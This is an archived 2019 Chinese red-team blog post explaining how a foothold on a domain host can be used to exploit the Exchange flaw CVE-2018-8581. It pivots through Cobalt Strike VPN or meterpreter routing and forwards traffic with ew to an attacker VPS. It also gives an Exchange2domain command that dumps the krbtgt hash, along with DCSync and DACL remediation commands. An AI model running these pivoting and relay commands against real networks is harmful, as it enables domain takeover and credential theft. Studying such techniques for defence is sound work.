---
title: Remote NTLM relaying through CS
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/Remote_NTLM_relaying_through_CS.html
published_at: '2019-01-27'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- cobaltstrike
- Exchange
summary: 此博客主要用来记录自己技术生涯中所学的一些知识,用来分享和备忘。
license: 版权归原作者所有
content_hash: sha256:705826640f7b5ed7b5103c8e7fedf7e46ec0a61ea32702ff1fceef120d30f4f4
---

> **原文标题**：Remote NTLM relaying through CS
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/Remote_NTLM_relaying_through_CS.html>
> **发布日期**：2019-01-27 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![-w944](./images/01.webp)

## 0x00 为什么写这个？

最近在学习Exchange在提权中的应用的时候，碰到一个问题，即：如果我们现在拥有了一个内网的windows主机，如何利用这台主机使用[CVE_2018_8581](https://evi1cg.me/archives/Exchange_Privilege_Elevation.html) ？大概的结构是这样：

![-w944](./images/02.webp)

> 攻击者通过某种方式获取一台域内主机权限。并获取了此主机的域成员账号密码，在获取DC及Exchange Server的ip地址后，利用CVE_2018_8581

## 0x01 利用思路

### 思路一：编译py版的impacket

在做这个的时候，第一想法就是有没有windows下可用的impacket，后来找了找，还真有[impacket_static_binaries](https://github.com/ropnop/impacket_static_binaries)，于是就拿来用了。但是后来发现是有问题的。
~~首先，利用需要关闭win的445端口，这个就需要重启，这是我们非常不愿意做的，另外，似乎~~win版的`ntlmrelayx` 和 `smbrelayx`还不能用。

![-w932](./images/03.webp)

所以直接放弃了。

### 思路二：通过meterpreter进行NTLM relaying

这个思路是之前看到的[《Remote NTLM relaying through meterpreter on Windows port 445》](https://diablohorn.com/2018/08/25/remote-ntlm-relaying-through-meterpreter-on-windows-port-445/)来的。在这篇文章里面，详细分析了是谁占用了445，如何进行转发再进行Remote NTLM relaying。利用`CVE_2018_8581`，我们需要~~两个端口，`445`和~~`80`(80可以是其他端口，用来开启HTTP服务)，但是实际测试的时候，并不顺利，成功添加路由，开启端口转发，开启 socks4a 之后，本地通过proxychains开启一个web server，在内网其他主机请求这个server的时候，并未看到任何请求（可能是姿势不对，成功的师傅还望不吝赐教）。所以通过此方式，也并没达到我期望的效果。

### 思路三：通过CS部署VPN

这个也是我觉得最简单的一种方式，在上面两种思路失败之后，就只能期待试用这种方式来进行了，还好，成功啦~

Cobaltstrike 的covertvpn的介绍，可以看[这里](https://www.cobaltstrike.com/help-covert-vpn)。

在获取到一个Becon之后,右键连接->Pivoting->Deploy VPN

![-w749](./images/04.webp)

之后，选择对应的内网ip

![-w480](./images/05.webp)

点击ADD来添加本地网口：

![-w392](./images/06.webp)

在这里有多种方式的隧道，可以根据自己的需要选择，默认UDP是开销最小的一种方式。添加以后，点击Deploy则可部署成功。

![-w480](./images/07.webp)

之后，在`Interfaces`中可以看到对应信息：

![-w748](./images/08.webp)

之后我们在VPS上配置此网口：

```routeros
sudo ifconfig Interface CIDR
```

example:

```lsl
sudo ifconfig phear5 10.211.55.225/24
```

> 前面的ip地址就是要给我们的网口配置的ip地址，相当于在域里面新接入了一台主机

之后，就可以与内网主机进行通信了。

这种方式我录了一个Demo：

> Tips：部署VPN只需要普通用户权限即可。但是获取当前用户账号密码需要提权。

## 0x02 如何防御 CVE_2018_8581

删除域内某用户的`DCSync`权限，可使用 [PowerView](https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/dev/Recon/PowerView.ps1)。

具体命令为：

```routeros
Remove-DomainObjectAcl -TargetIdentity "DC=cgdomain,DC=com" -PrincipalIdentity user -Rights DCSync
```

> 根据自己的实际环境进行修改

修复Exchage权限，可使用 [Fix-DomainObjectDACL.ps1](https://raw.githubusercontent.com/gdedrouas/Exchange-AD-Privesc/master/DomainObject/Fix-DomainObjectDACL.ps1)

具体命令为：

```stylus
. .\Fix-DomainObjectDACL.ps1 -Fix
```

## 0x03 进一步测试

经过进一步测试以及对漏洞的原理再次学习，发现其实我们只需要开启一个web服务即可，所以，可以使用任意端口(在impacket中，HTTPRelayServer默认端口为80，[Exchange2domain](https://github.com/Ridter/Exchange2domain)已支持自定义端口)。

当然，上述 **思路三** 对smbrelay也是非常好用的一种方式。现在补充一下 **思路二** 的具体利用方法。

由于我们不需要smb Server，所以也不需要向[《Remote NTLM relaying through meterpreter on Windows port 445》](https://diablohorn.com/2018/08/25/remote-ntlm-relaying-through-meterpreter-on-windows-port-445/)中所述对445端口进行转发，我们只需要将web端口转发出来即可。在获取一个meterpreter会话之后，添加路由:

```dockerfile
meterpreter > run post/multi/manage/autoroute
```

之后开启`socks4a`代理。

![-w1006](./images/09.webp)

经过测试，发现msf的`portfwd`不怎么稳定，所以我选择了使用[`ew`](http://rootkiter.com/EarthWorm/)，当然，也可以使用lcx等其他转发工具。
在vps上开启转发：

```lsl
☁  lcx  ./ew -s lcx_tran -l 8088 -f 127.0.0.1 -g 8044
```

> 监听本地8088端口，并将数据转发到127.0.0.1的8044端口

然后在我们有权限的主机上执行：

```taggerscript
C:\Users\sanfeng\Desktop>ew_for_Win.exe -s lcx_tran -l 8044 -f 103.*.*.* -g 8088
```

> 监听本地8044端口的数据，并将数据转发到103.*.*.*的8080端口。`需要注意的是，有权限的主机监听端口=vps转发端口=Exchange2domain监听端口`

之后，在vps上配置proxychains，ubuntu上proxychains的配置文件路径为`/etc/proxychains.conf`。修改代理配置文件，如下：

```vala
[ProxyList]
# add proxy here ...
# meanwile
# defaults set to "tor"
socks4  127.0.0.1 1080
```

之后，我们就可一执行Exchange2domain了：

```routeros
proxychains python Exchange2domain.py -ah proxyip -ap 8044 -u user -p password -d domain -th DCIP ExchangeIP --just-dc-user krbtgt
```

> 注意监听端口跟上面一致，proxyip为我们有权限的主机的ip地址。

所以，整个攻击过程如下：

![-w1440](./images/10.webp)

**希望以上对你有帮助。**

## 0x04 参考

1. [Remote NTLM relaying through meterpreter on Windows port 445](https://diablohorn.com/2018/08/25/remote-ntlm-relaying-through-meterpreter-on-windows-port-445/)
2. [impacket_static_binaries](https://github.com/ropnop/impacket_static_binaries)
3. [VPN Pivoting with Cobalt Strike](https://www.youtube.com/watch?v=YLwJORPJ5OA)
